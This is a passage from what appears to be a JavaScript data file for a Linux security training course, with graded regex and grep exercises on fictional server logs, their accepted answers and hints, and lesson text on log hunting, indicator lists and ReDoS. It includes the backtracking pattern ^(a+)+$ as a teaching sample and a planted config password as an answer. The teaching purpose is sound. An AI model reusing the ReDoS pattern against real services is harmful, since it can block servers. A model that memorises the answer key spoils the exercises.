value",type:"simulated_state",condition:"rx-keep",see:{t:"Perl patterns",id:"s-perl-patterns"},near:[{k:"if",cond:"rx-p ~ /^keep user=\\\\w\\+$/",html:"Now the label is part of the match. Put <code>\\K</code> behind the equals sign."},{k:"if",cond:"rx-p ~ /^keep \\\\K/",html:"<code>\\K</code> forgets what stands <strong>before</strong> it. So the label comes first."}],hints:["Write the label, then the sign that forgets it, then the value.","<code>user=</code>, then <code>\\K</code>, then one or more word characters: <code>\\w+</code>.","The pattern is <code>user=\\K\\w+</code>"],learnHtml:"Often you need the value, not its label. <code>\\K</code> keeps only what comes after it. The label must be there, but it is not part of the match. The tester has switched to <code>grep -P</code> for this.",answer:{steps:["The pattern is <code>user=\\K\\w+</code>"]},titleHtml:"Exercise 8: only the value"},{id:"not",title:"Exercise 9: not followed by",type:"simulated_state",condition:"rx-not",see:{t:"Perl patterns",id:"s-perl-patterns"},near:[{k:"if",cond:"rx-p ~ /^not Failed password for$/",html:"This also finds the lines with invalid user. Add a space and <code>(?!invalid)</code>."},{k:"if",cond:"rx-p ~ /^not .*\\(\\?=/",html:"<code>(?=...)</code> means that it <strong>must</strong> come. You need <code>(?!...)</code>."},{k:"if",cond:"rx-p ~ /^not .*for\\(\\?!/",html:"There is a space between &quot;for&quot; and the name. It belongs before the look-ahead."}],hints:["Write the text that all lines have in common, until just before the name.","Behind <code>for </code> comes the look-ahead: <code>(?!invalid)</code>.","The pattern is <code>Failed password for (?!invalid)</code>"],learnHtml:"In this log, &quot;invalid user&quot; means that the account does not exist. Failed passwords for real accounts are much more interesting, because somebody knows the name. The look-ahead checks what comes next without taking it.",answer:{steps:["The pattern is <code>Failed password for (?!invalid)</code>"]},titleHtml:"Exercise 9: not followed by"},{id:"bomb",title:"Exercise 10: watch the pattern that never ends, then write a better one",type:"simulated_state",condition:"rx-stopped && rx-bomb",see:{t:"Patterns that never end",id:"s-patterns-that-never-end"},near:[{k:"if",cond:"rx-stopped && !rx-bomb",html:"That was the bomb. Now write a pattern without a repetition inside of a repetition."},{k:"if",cond:"rx-bomb && !rx-stopped",html:"That is the good one. Now type the dangerous one too, <code>^(a+)+$</code>, and see what happens."}],hints:["Type <code>^(a+)+$</code> exactly like that, and read the message.","Now think: what does the outer plus add? Nothing.","First <code>^(a+)+$</code>, then the pattern <code>^a+$</code>"],learnHtml:"Two repetitions inside each other can share the letters in countless ways. When the line does not fit, all of them are tried. On a server, one request with such a line can block a processor. This is called <strong>ReDoS</strong>.",answer:{steps:["First <code>^(a+)+$</code>, then the pattern <code>^a+$</code>"]},titleHtml:"Exercise 10: watch the pattern that never ends, then write a better one"},{id:"real",title:"In the terminal: how many failed passwords in `~/auth.log` were for accounts that exist?",detail:"Lines of accounts that do not exist say `invalid user`. Two small greps or one with `-P`, as you like.",type:"answer_submitted",prompt:"Number of lines",accept:["225"],see:{t:"Perl patterns",id:"s-perl-patterns"},near:[{k:"cmd",re:`^grep -cE? '?"?Failed password'?"? `,fl:"",html:"That counts all failed passwords. Leave out the lines with <code>invalid user</code>."},{k:"cmd",re:"^grep .*-c?E .*\\(\\?!",fl:"",html:"Look-ahead needs <code>-P</code>, not <code>-E</code>."}],hints:["Your pattern from exercise 9 works here. Which option of grep counts?","<code>-c</code> counts, <code>-P</code> switches to Perl patterns.","<code>grep -cP &#39;Failed password for (?!invalid)&#39; auth.log</code> prints <strong>225</strong>."],learnHtml:"Now with a real log. Most attacks try names that do not exist here. A failed password for an existing account tells you that somebody knows our names, or guesses well.",answer:{v:"225"},titleHtml:"In the terminal: how many failed passwords in <code>~/auth.log</code> were for accounts that exist?",detailHtml:"Lines of accounts that do not exist say <code>invalid user</code>. Two small greps or one with <code>-P</code>, as you like."},{id:"in",title:"Everybody here logs in with a key. One person got in with a password. Print only the name",type:"answer_submitted",prompt:"Login name",accept:["martin"],see:{t:"Perl patterns",id:"s-perl-patterns"},near:[{k:"cmd",re:"Accepted publickey",fl:"",html:"Those are the normal logins with a key. Search for <code>Accepted password</code>."},{k:"ans",v:"198.51.100.201",html:"That is where the login came from. Remember it. The question asks for the name."}],hints:["The line begins with &quot;Accepted password for&quot;. What comes behind it is the name.","<code>grep -oP &#39;Accepted password for \\K\\w+&#39;</code> and the name of the file.","<code>grep -oP &#39;Accepted password for \\K\\w+&#39; auth.log</code> prints <strong>martin</strong>."],learnHtml:"The rule at Harbourline is: keys only. So a login with a password should not exist. <code>-o</code> prints only the match, and <code>\\K</code> cuts off the label. Then nothing remains but the name.",answer:{v:"martin"},titleHtml:"Everybody here logs in with a key. One person got in with a password. Print only the name"},{id:"net",title:"How many different addresses from the network 198.51.100.0/24 appear in the log?",detail:"`-o` prints only the match, `sort -u` removes repetitions.",type:"answer_submitted",prompt:"Number of addresses",accept:["3"],see:{t:"An address in a pattern",id:"s-an-address-in-a-pattern"},near:[{k:"cmd",re:"uniq",fl:"",html:"<code>uniq</code> only sees repetitions that stand next to each other. Use <code>sort -u</code>."},{k:"cmd",re:"^grep (?!.*-\\w*o)",fl:"",html:"Without <code>-o</code> you get whole lines, and all of them are different."}],hints:["Write the three numbers that are fixed, with real dots. Then a number of 1 to 3 digits.","<code>-o</code> prints only the addresses. Then <code>sort -u</code> leaves each one once.","<code>grep -oE &#39;198\\.51\\.100\\.[0-9]+&#39; auth.log | sort -u</code> shows <strong>3</strong> addresses."],learnHtml:"Attackers often use several machines in one network. If you know how many, you can block the whole range instead of single addresses.",answer:{v:"3"},titleHtml:"How many different addresses from the network 198.51.100.0/24 appear in the log?",detailHtml:"<code>-o</code> prints only the match, <code>sort -u</code> removes repetitions."}],flags:[],quiz:[{id:"q1",prompt:"What does `^ERROR|WARN` find?",options:["Lines that contain both words","Lines that begin with ERROR or with WARN","Lines with the exact text ERROR|WARN","Lines with ERROR at the start, or with WARN anywhere"],correct:3,explanation:"`|` splits the whole pattern. Put the choice into a group: `^(ERROR|WARN)`.",promptHtml:"What does <code>^ERROR|WARN</code> find?",optionsHtml:["Lines that contain both words","Lines that begin with ERROR or with WARN","Lines with the exact text ERROR|WARN","Lines with ERROR at the start, or with WARN anywhere"],explHtml:"<code>|</code> splits the whole pattern. Put the choice into a group: <code>^(ERROR|WARN)</code>."},{id:"q2",prompt:"`([0-9]{1,3}\\.){3}[0-9]{1,3}` also accepts 999.999.999.999. Is that a problem?",options:["For searching a log mostly not","The pattern does not accept it, `{1,3}` stops at 255","No, never, because nobody can type such an address","Yes, always"],correct:0,explanation:"A pattern describes the shape, not the meaning. For a real check, use a function of your language that knows addresses.",promptHtml:"<code>([0-9]{1,3}\\.){3}[0-9]{1,3}</code> also accepts 999.999.999.999. Is that a problem?",optionsHtml:["For searching a log mostly not","The pattern does not accept it, <code>{1,3}</code> stops at 255","No, never, because nobody can type such an address","Yes, always"],explHtml:"A pattern describes the shape, not the meaning. For a real check, use a function of your language that knows addresses."},{id:"q3",prompt:'You use `name=".*"` on `name="Tom" door="gate-1"`. What is matched?',options:["Only `Tom`, without the quotes",'`name="Tom"`, because it stops at the first quote',"Nothing, because a quote needs a backslash","Everything up to the last quote"],correct:3,explanation:'Quantifiers are greedy: they take as much as they can. `"[^"]*"` stops at the next quote.',promptHtml:"You use <code>name=&quot;.*&quot;</code> on <code>name=&quot;Tom&quot; door=&quot;gate-1&quot;</code>. What is matched?",optionsHtml:["Only <code>Tom</code>, without the quotes","<code>name=&quot;Tom&quot;</code>, because it stops at the first quote","Nothing, because a quote needs a backslash","Everything up to the last quote"],explHtml:"Quantifiers are greedy: they take as much as they can. <code>&quot;[^&quot;]*&quot;</code> stops at the next quote."},{id:"q4",prompt:"A website checks inputs with `^(a+)+$` on the server. Why is that dangerous?",options:["It stores each input, until the memory is full","One short input can block the processor","It does not see the difference between a and A","It lets every letter through, so the check is useless"],correct:1,explanation:"This attack is called ReDoS. Each additional character doubles the work. Avoid a repeated group with a repetition inside.",promptHtml:"A website checks inputs with <code>^(a+)+$</code> on the server. Why is that dangerous?",optionsHtml:["It stores each input, until the memory is full","One short input can block the processor","It does not see the difference between a and A","It lets every letter through, so the check is useless"],explHtml:"This attack is called ReDoS. Each additional character doubles the work. Avoid a repeated group with a repetition inside."},{id:"q5",prompt:"`grep -E '\\d+'` finds no numbers. Why?",options:["`\\d` belongs to Perl patterns, so it needs `grep -P`","The plus sign needs a backslash","The numbers are too long","`-E` leaves out all digits"],correct:0,explanation:"There are several dialects. `\\d`, look-around and `\\K` exist in `-P`, not in `-E`.",promptHtml:"<code>grep -E &#39;\\d+&#39;</code> finds no numbers. Why?",optionsHtml:["<code>\\d</code> belongs to Perl patterns, so it needs <code>grep -P</code>","The plus sign needs a backslash","The numbers are too long","<code>-E</code> leaves out all digits"],explHtml:"There are several dialects. <code>\\d</code>, look-around and <code>\\K</code> exist in <code>-P</code>, not in <code>-E</code>."}],groups:[{title:"Choices and groups",checks:["alt","grp","ip","edge","time","twice"]},{title:"Take only what you need",checks:["lazy","keep","not","bomb"]},{title:"On the gateway log",checks:["real","in","net"]}],walk:`<ol>
<li><code>ERROR|CRIT</code></li>
<li><code>^(ERROR|WARN)</code></li>
<li><code>([0-9]{1,3}\\.){3}[0-9]{1,3}</code></li>
<li><code>\\broot\\b</code></li>
<li><code>^([01][0-9]|2[0-3]):[0-5][0-9]$</code></li>
<li><code>([a-z]+) \\1</code></li>
<li><code>name=&quot;[^&quot;]*&quot;</code></li>
<li><code>user=\\K\\w+</code></li>
<li><code>Failed password for (?!invalid)</code></li>
<li><code>^(a+)+$</code>, then <code>^a+$</code></li>
<li><code>grep -cP &#39;Failed password for (?!invalid)&#39; auth.log</code></li>
<li><code>grep -oP &#39;Accepted password for \\K\\w+&#39; auth.log</code></li>
<li><code>grep -oE &#39;198\\.51\\.100\\.[0-9]+&#39; auth.log | sort -u</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to choose between words, and repeat a whole group</li>
<li>How to match a number in a range, and the edge of a word</li>
<li>How to take only the part of a line that you need</li>
<li>Why some patterns can stop a server</li>
</ul>
<h2 id="s-choices-and-groups">Choices and groups</h2>
<p><code>|</code> means <strong>or</strong>. It splits the whole pattern into two halves, so <code>^ERROR|WARN</code> means &quot;ERROR at the start, or WARN anywhere&quot;. With round brackets you say how far the choice goes:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Pattern</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><code>ERROR|CRIT</code></td>
<td>One of the two words</td>
</tr>
<tr>
<td><code>^(ERROR|WARN)</code></td>
<td>One of the two at the start of the line</td>
</tr>
<tr>
<td><code>gr(a|e)y</code></td>
<td>gray or grey</td>
</tr>
<tr>
<td><code>(ab)+</code></td>
<td>ab, abab, ababab ...</td>
</tr>
<tr>
<td><code>([0-9]{1,3}\\.){3}</code></td>
<td>Three times: a number and a dot</td>
</tr>
</tbody></table></div>
<p>A part in brackets is called a <strong>group</strong>. A quantifier behind it repeats the whole group.</p>
<p>The groups are numbered from left to right. <code>\\1</code> means &quot;the same text that group 1 has matched&quot;. <code>([a-z]+) \\1</code> finds a word that stands twice.</p>
<h2 id="s-an-address-in-a-pattern">An address in a pattern</h2>
<pre><code>([0-9]{1,3}\\.){3}[0-9]{1,3}
</code></pre>
<p>Three times &quot;number and dot&quot;, and then a last number. This also accepts 999.999.999.999. For searching in a log, that is fine: such numbers do not appear there. To <strong>check</strong> an input, a pattern is the wrong tool. Every programming language has a function that really knows addresses.</p>
<h2 id="s-numbers-in-a-range">Numbers in a range</h2>
<p>A pattern sees characters, not numbers. &quot;From 0 to 23&quot; has to be described digit by digit:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Range</th>
<th>Pattern</th>
</tr>
</thead>
<tbody><tr>
<td>0 to 59 with two digits</td>
<td><code>[0-5][0-9]</code></td>
</tr>
<tr>
<td>00 to 23</td>
<td><code>([01][0-9]|2[0-3])</code></td>
</tr>
<tr>
<td>1 to 12</td>
<td><code>([1-9]|1[0-2])</code></td>
</tr>
<tr>
<td>0 to 255</td>
<td><code>(25[0-5]|2[0-4][0-9]|1[0-9][0-9]|[1-9]?[0-9])</code></td>
</tr>
</tbody></table></div>
<p>If this gets long, use awk (lab 7). It can calculate.</p>
<h2 id="s-the-edge-of-a-word">The edge of a word</h2>
<p><code>\\b</code> is the place between a word character (letter, digit, <code>_</code>) and something else. <code>\\broot\\b</code> finds the user root, but not rootkit or chroot. <code>grep -w root</code> does the same without a pattern. GNU tools also know <code>\\&lt;</code> for the start and <code>\\&gt;</code> for the end of a word.</p>
<p>For an address, <code>\\b</code> helps against the longer neighbour: <code>\\b10\\.20\\.4\\.1\\b</code> does not find 10.20.4.17.</p>
<h2 id="s-greedy">Greedy</h2>
<p><code>*</code> and <code>+</code> take as much as they can, and give back only what they must. That is called <strong>greedy</strong>.</p>
<pre><code>name=&quot;Tom&quot; door=&quot;gate-1&quot;
&quot;        .*            &quot;      from the first quote to the last one
&quot;[^&quot;]*&quot;                       from a quote to the next one
</code></pre>
<p>The remedy is to say which characters may stand in between: <code>[^&quot;]*</code> means &quot;anything but a quote&quot;. This works in every tool, and it is fast. In Perl patterns, you can also write <code>.*?</code>, which takes as little as possible.</p>
<h2 id="s-perl-patterns">Perl patterns</h2>
<p><code>grep -P</code> uses the dialect of the language Perl, called <strong>PCRE</strong>. Python, PHP, JavaScript and most platforms for logs use something very similar.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Pattern</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><code>\\d</code>, <code>\\w</code>, <code>\\s</code></td>
<td>A digit, a word character, white space</td>
</tr>
<tr>
<td><code>\\D</code>, <code>\\W</code>, <code>\\S</code></td>
<td>The opposite</td>
</tr>
<tr>
<td><code>.*?</code>, <code>+?</code></td>
<td>As few as possible</td>
</tr>
<tr>
<td><code>(?i)</code></td>
<td>From here on, ignore upper and lower case</td>
</tr>
<tr>
<td><code>(?=abc)</code></td>
<td>Look ahead: abc must come next, but is not part of the match</td>
</tr>
<tr>
<td><code>(?!abc)</code></td>
<td>abc must <strong>not</strong> come next</td>
</tr>
<tr>
<td><code>(?&lt;=abc)</code></td>
<td>Look behind: abc must stand before</td>
</tr>
<tr>
<td><code>\\K</code></td>
<td>Forget everything matched so far</td>
</tr>
<tr>
<td><code>(?&lt;name&gt;...)</code></td>
<td>A group with a name</td>
</tr>
</tbody></table></div>
<p><code>\\w</code> and <code>\\s</code> also work in GNU grep without <code>-P</code>, <code>\\d</code> does not. There, <code>\\d</code> silently searches for the letter d. If a pattern with <code>\\d</code> finds nothing, this is why.</p>
<p>Together with <code>-o</code>, <code>\\K</code> takes one value out of a line:</p>
<pre><code>grep -oP &#39;Accepted password for \\K\\w+&#39; auth.log
</code></pre>
<h2 id="s-patterns-that-never-end">Patterns that never end</h2>
<p>The engine behind Perl patterns tries one way after the other to make the pattern fit. This is called <strong>backtracking</strong>. For <code>^(a+)+$</code>, there are countless ways to share the letters between the inner and the outer plus. If the line does <strong>not</strong> fit in the end, all of them are tried. Each further letter doubles the work: 30 letters mean about a billion steps.</p>
<p>An attacker needs only one input field for this. The attack is called <strong>ReDoS</strong>, regular expression denial of service.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Dangerous</th>
<th>Better</th>
</tr>
</thead>
<tbody><tr>
<td><code>^(a+)+$</code></td>
<td><code>^a+$</code></td>
</tr>
<tr>
<td><code>(.*,)+x</code></td>
<td><code>([^,]*,)+x</code></td>
</tr>
<tr>
<td><code>(\\w|\\d)+</code></td>
<td><code>\\w+</code></td>
</tr>
</tbody></table></div>
<p>The rule: never repeat a group that has a repetition inside, unless the parts cannot overlap. <code>grep</code> and <code>grep -E</code> work differently, they walk through the text only once. They are safe from this, as long as you do not use <code>\\1</code>. The Regex Tester stops after 100,000 steps, <code>grep -P</code> also has a limit and gives up with an error.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.pcre.org/current/doc/html/pcre2pattern.html" target="_blank" rel="noopener noreferrer">PCRE2 pattern syntax</a></li>
<li><a href="https://owasp.org/www-community/attacks/Regular_expression_Denial_of_Service_-_ReDoS" target="_blank" rel="noopener noreferrer">OWASP: Regular expression denial of service</a></li>
<li><a href="https://swtch.com/~rsc/regexp/regexp1.html" target="_blank" rel="noopener noreferrer">Russ Cox: Regular expression matching can be simple and fast</a></li>
</ul>
`,module:"27-text"},{schema_version:1,id:"04-grep",title:"grep in depth",summary:"The booking service crashed this morning, and there is a stranger in the logs of three servers. Find the cause and every trace, with one tool and the right options.",track:"core",difficulty:"beginner",estimated_minutes:50,tags:["linux","grep","logs","indicators"],objectives:["Search many files at once","Show what happened before and after a line","Search for a whole list of indicators","Use grep in a script"],standards:{mitre_attack:["T1078","T1552.001"],nist:["SP 800-92","SP 800-61"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["text"],data:["srvlogs"],start:"/home/learner/srv-logs",apps:["terminal","files","editor","tester","guide"],open:["terminal"],banner:!1,notify:{title:"From: Mary",body:"The booking service was down this morning, and Paige saw a strange login last night. All logs are in ~/srv-logs. Can you look?",icon:"report"}},checks:[{id:"any",title:"How many lines of `app01/booking.log` contain the word error, in any spelling?",type:"answer_submitted",prompt:"Number of lines",accept:["53"],see:{t:"What to match",id:"s-what-to-match"},near:[{k:"cmd",re:`^grep -c ('|")?error`,fl:"",html:"That finds only small letters. Add <code>-i</code>."},{k:"cmd",re:"^grep -i(?!.*-\\w*c)(?!.*wc)",fl:"",html:"Now count them, with <code>-ci</code>."}],hints:["One option counts, another one ignores upper and lower case.","<code>-c</code> and <code>-i</code>. You can write them together.","<code>grep -ci error app01/booking.log</code> prints <strong>53</strong>."],learnHtml:"Programs do not agree on how to write &quot;error&quot;. This log has ERROR, Error and errors. If you search for only one of them, you miss the others and draw the wrong conclusion.",answer:{v:"53"},titleHtml:"How many lines of <code>app01/booking.log</code> contain the word error, in any spelling?"},{id:"conf",title:"Show `app01/booking.ini` without comments and empty lines. Which port does the service really use?",detail:"Comments begin with `#` or `;`.",type:"answer_submitted",prompt:"Port",accept:["3000"],see:{t:"What to match",id:"s-what-to-match"},near:[{k:"ans",v:"8080",html:"This line begins with <code>;</code>. It is a comment and does not count."},{k:"cmd",re:"^cat .*booking\\.ini",fl:"",html:"Two ports! One of them is only a comment. Leave the comments out with <code>-v</code>."}],hints:["You want all lines that do <strong>not</strong> begin with <code>#</code> or <code>;</code> and are not empty.","<code>-v</code> turns it around. <code>^[#;]</code> is a comment, <code>^$</code> an empty line. Join them with <code>|</code>.","<code>grep -vE &#39;^[#;]|^$&#39; app01/booking.ini</code> shows port = <strong>3000</strong>."],learnHtml:"Half of a configuration is comments, and some old settings are only switched off, not deleted. <code>-v</code> turns the search around: you see what counts and nothing else.",answer:{v:"3000"},titleHtml:"Show <code>app01/booking.ini</code> without comments and empty lines. Which port does the service really use?",detailHtml:"Comments begin with <code>#</code> or <code>;</code>."},{id:"berth",title:"How many lines of `booking.log` mention berth 4? Not berth 41 or 48",type:"answer_submitted",prompt:"Number of lines",accept:["27"],see:{t:"What to match",id:"s-what-to-match"},near:[{k:"cmd",re:`^grep -c ('|")berth 4('|") `,fl:"",html:"This also counts berth 40 to 48. Add <code>-w</code>."},{k:"cmd",re:"^grep .*berth 4 ",fl:"",html:"Without quotes, <code>4</code> is taken as the name of a file. Write <code>&#39;berth 4&#39;</code>."}],hints:["There is an option for whole words.","It is <code>-w</code>. Put the text in quotes, because it contains a space.","<code>grep -cw &#39;berth 4&#39; app01/booking.log</code> prints <strong>27</strong>."],learnHtml:"&quot;berth 4&quot; is also the beginning of &quot;berth 41&quot;. <code>-w</code> demands that the match stands alone, with no letter or digit next to it. This is a common mistake with short numbers and with addresses.",answer:{v:"27"},titleHtml:"How many lines of <code>booking.log</code> mention berth 4? Not berth 41 or 48"},{id:"line",title:"The service stopped with the word `FATAL`. In which line of `booking.log`?",type:"answer_submitted",prompt:"Line number",accept:["526"],see:{t:"What to print",id:"s-what-to-print"},near:[{k:"cmd",re:"^grep -c FATAL",fl:"",html:"<code>-c</code> tells you how many. <code>-n</code> tells you where."}],hints:["One option adds the number of the line.","<code>-n</code>, for number.","<code>grep -n FATAL app01/booking.log</code> begins with <strong>526</strong>."],learnHtml:"Programs write FATAL when they give up. A line number helps you to find the place again, in an editor or in a report.",answer:{v:"526"},titleHtml:"The service stopped with the word <code>FATAL</code>. In which line of <code>booking.log</code>?"},{id:"before",title:"Look at the three lines before it. Which setting had somebody changed?",type:"answer_submitted",prompt:"Name of the setting",accept:["pool_size","pool size"],see:{t:"Around the match",id:"s-around-the-match"},near:[{k:"cmd",re:"^grep -A",fl:"",html:"<code>-A</code> shows what comes after. For the cause, look before: <code>-B 3</code>."},{k:"ans",v:"ops",html:"That is who changed it. The question asks for the setting."}],hints:["B stands for before.","<code>grep -B 3 FATAL app01/booking.log</code>. The first line of the result tells who changed what.","Somebody changed <strong>pool_size</strong> from 40 to 4. The service had only four connections to the database left."],learnHtml:"The cause stands before the crash. With <code>-B 3</code> you see three more lines. Read them as a story: what changed, what was the first problem, what came next?",answer:{v:"pool_size"},titleHtml:"Look at the three lines before it. Which setting had somebody changed?"},{id:"after",title:"And the lines after it: in which file did the program stop? Give the first one",detail:"Only the name, for example `server.js`.",type:"answer_submitted",prompt:"File name",accept:["pool.js","pool.js:118","/^\\S*\\bpool\\.js\\S*$/"],see:{t:"Around the match",id:"s-around-the-match"},near:[{k:"ans",v:"server.js",html:"That is where it all began, the last line of the trace. The program stopped in the first one."},{k:"ans",v:"berth.js",html:"This function called the one that failed. Look one line higher."}],hints:["A stands for after.","<code>grep -A 3 FATAL app01/booking.log</code>. Look at the first line that begins with at.","The first line says /srv/booking/lib/<strong>pool.js</strong>, line 118."],learnHtml:"Below the message stands a stack trace: the functions that were active, the innermost first. For a developer, the first line is worth more than the whole rest of the log.",answer:{v:"pool.js"},titleHtml:"And the lines after it: in which file did the program stop? Give the first one",detailHtml:"Only the name, for example <code>server.js</code>."},{id:"literal",title:"How many lines contain exactly the text `price[eur]`?",detail:"Square brackets mean something in a pattern. Here, they should not.",type:"answer_submitted",prompt:"Number of lines",accept:["22"],see:{t:"What to match",id:"s-what-to-match"},near:[{k:"cmd",re:`^grep -c ('|")?price\\[eur\\]`,fl:"",html:"As a pattern, <code>[eur]</code> is one letter. Add <code>-F</code>."},{k:"cmd",re:`^grep .*price('|")? `,fl:"",html:"This also counts the other currencies."}],hints:["Try it without an option first. Nothing? Then tell grep that this is not a pattern.","<code>-F</code> stands for fixed string. Quotes are needed for the shell.","<code>grep -cF &#39;price[eur]&#39; app01/booking.log</code> prints <strong>22</strong>."],learnHtml:"As a pattern, <code>price[eur]</code> means: price, and then <strong>one</strong> of the letters e, u or r. So it finds nothing here. <code>-F</code> switches all special meanings off.",answer:{v:"22"},titleHtml:"How many lines contain exactly the text <code>price[eur]</code>?",detailHtml:"Square brackets mean something in a pattern. Here, they should not."},{id:"files",title:"The stranger came from 198.51.100.201. In how many files below `~/srv-logs` does this address appear?",type:"answer_submitted",prompt:"Number of files",accept:["4","four"],see:{t:"Many files",id:"s-many-files"},near:[{k:"cmd",re:"^grep -r (?!.*-l)",fl:"",html:"That prints every line. Add <code>-l</code> to see only the names."},{k:"cmd",re:"^grep -l .*(?<! \\.)$",fl:"",html:"Without <code>-r</code>, grep does not go into folders."},{k:"ans",v:"3",html:"One of them is not a text file, but the address is in there too."}],hints:["One option goes into all folders, another one prints only the names.","<code>grep -rl 198.51.100.201 .</code> The dot at the end means: this folder.","<code>grep -rl 198.51.100.201 .</code> lists <strong>4</strong> files."],learnHtml:"You have one address, and you do not know which systems it has touched. A search through the whole folder answers that in a second. <code>-l</code> shows only names, so that you are not flooded with lines.",answer:{v:"4"},titleHtml:"The stranger came from 198.51.100.201. In how many files below <code>~/srv-logs</code> does this address appear?"},{id:"secret",title:"Paige says that a password lies around in an `.ini` file. Search only files of this kind. What is the active password?",type:"answer_submitted",prompt:"Password",accept:["Crane-Lantern-58"],see:{t:"Many files",id:"s-many-files"},near:[{k:"ans",v:"changeme",html:"This line begins with <code>#</code>. It is not active."},{k:"cmd",re:"^grep -r password",fl:"",html:"That works too, but it also finds the note in README.txt. Limit it with <code>--include=&#39;*.ini&#39;</code>."}],hints:["<code>--include=&#39;*.ini&#39;</code> with <code>-r</code>.","<code>grep -r --include=&#39;*.ini&#39; password .</code> shows two lines. One of them is a comment.","The active one is <strong>Crane-Lantern-58</strong>. It belongs into a vault, not into a file."],learnHtml:"Passwords in configuration files are among the first things that an intruder searches for, with exactly this command. So search first. <code>--include</code> limits the search to certain names.",answer:{v:"Crane-Lantern-58"},titleHtml:"Paige says that a password lies around in an <code>.ini</code> file. Search only files of this kind. What is the active password?"},{id:"iocs",title:"`~/iocs.txt` is a list of known bad signs. Search all logs for the whole list at once. How many of the six signs appear?",type:"answer_submitted",prompt:"Number",accept:["2","two"],see:{t:"A list of indicators",id:"s-a-list-of-indicators"},near:[{k:"cmd",re:"^grep -r?f",fl:"",html:"Without <code>-F</code>, every dot matches any character. Write <code>-Ff</code>."},{k:"ans",v:"3",html:"The line &quot;binary file matches&quot; is only a message. Count the signs."},{k:"ans",v:"6",html:"That is how many are in the list. How many of them appear in the logs?"}],hints:["You need <code>-f</code> for the list, and <code>-F</code>, because addresses are full of dots.","<code>grep -rhoFf ~/iocs.txt .</code> prints every hit. <code>sort | uniq -c</code> sums them up.","<code>grep -rhoFf ~/iocs.txt . | sort | uniq -c</code> shows <strong>2</strong> of the six signs: the address, and the tool curl/8.10.1."],learnHtml:"Such lists come from other companies, authorities or your own tools. <code>-f</code> reads all patterns from the file. <code>-o</code> prints only what was found, <code>-h</code> leaves out the file names, and then you can count.",answer:{v:"2"},titleHtml:"<code>~/iocs.txt</code> is a list of known bad signs. Search all logs for the whole list at once. How many of the six signs appear?"},{id:"old",title:"Yesterday's log is packed: `app01/booking.log.1.gz`. How many warnings (`WARN`) does it contain?",type:"answer_submitted",prompt:"Number of lines",accept:["28"],see:{t:"Many files",id:"s-many-files"},near:[{k:"cmd",re:"^grep .*\\.gz",fl:"",html:"grep sees only the packed bytes. Use <code>zgrep</code>."}],hints:["grep for packed files has one letter more.","<code>zgrep</code> knows all options of grep, also <code>-c</code>.","<code>zgrep -c WARN app01/booking.log.1.gz</code> prints <strong>28</strong>."],learnHtml:"Logs are packed after a day. If you search only the newest file, you see only the newest part of the story. <code>zgrep</code> unpacks in memory and then does the same as grep.",answer:{v:"28"},titleHtml:"Yesterday&#39;s log is packed: <code>app01/booking.log.1.gz</code>. How many warnings (<code>WARN</code>) does it contain?"},{id:"list",title:"Save every line about 198.51.100.201 from the web server's `access.log` to `~/stranger.log`",type:"simulated_state",condition:"lines(/home/learner/stranger.log, 84) && has(/home/learner/stranger.log, /export\\/customers\\.csv/) && !has(/home/learner/stranger.log, /^(?!198\\.51\\.100\\.201 |$)/m)",see:{t:"Many files",id:"s-many-files"},near:[{k:"if",cond:"has(/home/learner/stranger.log, /^web01/m)",html:"The file name stands in front of each line. Search in one file only, or add <code>-h</code>."},{k:"if",cond:"has(/home/learner/stranger.log, /sshd/)",html:"These are lines from the gateway. The task wants only web01/access.log."},{k:"if",cond:"has(/home/learner/stranger.log, /^\\d+:/m)",html:"Without <code>-n</code>, please. The numbers do not belong to the log."}],hints:["Search in one file and send the result to another one with <code>&gt;</code>.","<code>grep -F 198.51.100.201 web01/access.log</code>, and then <code>&gt; ~/stranger.log</code>.","<code>grep -F 198.51.100.201 web01/access.log &gt; ~/stranger.log</code>"],learnHtml:"In an investigation, you save the raw lines about a suspect in one file. Others can check your work with it, and later you can cut it into columns.",answer:{cmds:["grep -F 198.51.100.201 web01/access.log > ~/stranger.log"]},titleHtml:"Save every line about 198.51.100.201 from the web server&#39;s <code>access.log</code> to <code>~/stranger.log</code>"},{id:"script",title:"Write a script `~/check.sh` that prints `ALARM` if the address is in the log that you give it, and `clean` if not. It must not print the lines",detail:"Use `grep -q`. Then run it on `gw01/auth.log` and on `app01/booking.log`.",type:"simulated_state",condition:"has(/home/learner/check.sh, /grep\\s+(-\\w+\\s+)*-\\w*q/) && said(/check\\.sh .*auth\\.log/, /^ALARM\\s*$/) && said(/check\\.sh .*booking\\.log/, /^clean\\s*$/)",see:{t:"grep as a question",id:"s-grep-as-a-question"},near:[{k:"if",cond:"exists(/home/learner/check.sh) && !has(/home/learner/check.sh, /-\\w*q/)",html:"The script should not print the lines. Add <code>-q</code> to grep."},{k:"if",cond:"has(/home/learner/check.sh, /-\\w*q/) && !tried(/check\\.sh /)",html:"Now run it: <code>~/check.sh gw01/auth.log</code>. If permission is denied, use <code>chmod +x ~/check.sh</code>."},{k:"if",cond:"said(/check\\.sh .*auth/, /^ALARM/) && !tried(/check\\.sh .*booking/)",html:"The first one is right. Now test it with a log that is clean: <code>~/check.sh app01/booking.log</code>."}],hints:["The whole script stands in the lesson. Write it with <code>nano ~/check.sh</code> or in the Text Editor.","Make it executable with <code>chmod +x ~/check.sh</code>. Then give it a file: <code>~/check.sh gw01/auth.log</code>.","<code>if grep -qF &#39;198.51.100.201&#39; &quot;$1&quot;; then echo ALARM; else echo clean; fi</code> below the line <code>#!/bin/bash</code>. Then run it with both logs."],learnHtml:"Now nobody has to look any more. <code>-q</code> stays silent and only answers yes or no. In the next months, you will write many small checks like this one.",answer:{cmds:[`printf '%s\\n' '#!/bin/bash' 'if grep -qF "198.51.100.201" "$1"; then' '    echo ALARM' 'else' '    echo clean' 'fi' > ~/check.sh`,"chmod +x ~/check.sh","~/check.sh gw01/auth.log","~/check.sh app01/booking.log"]},titleHtml:"Write a script <code>~/check.sh</code> that prints <code>ALARM</code> if the address is in the log that you give it, and <code>clean</code> if not. It must not print the 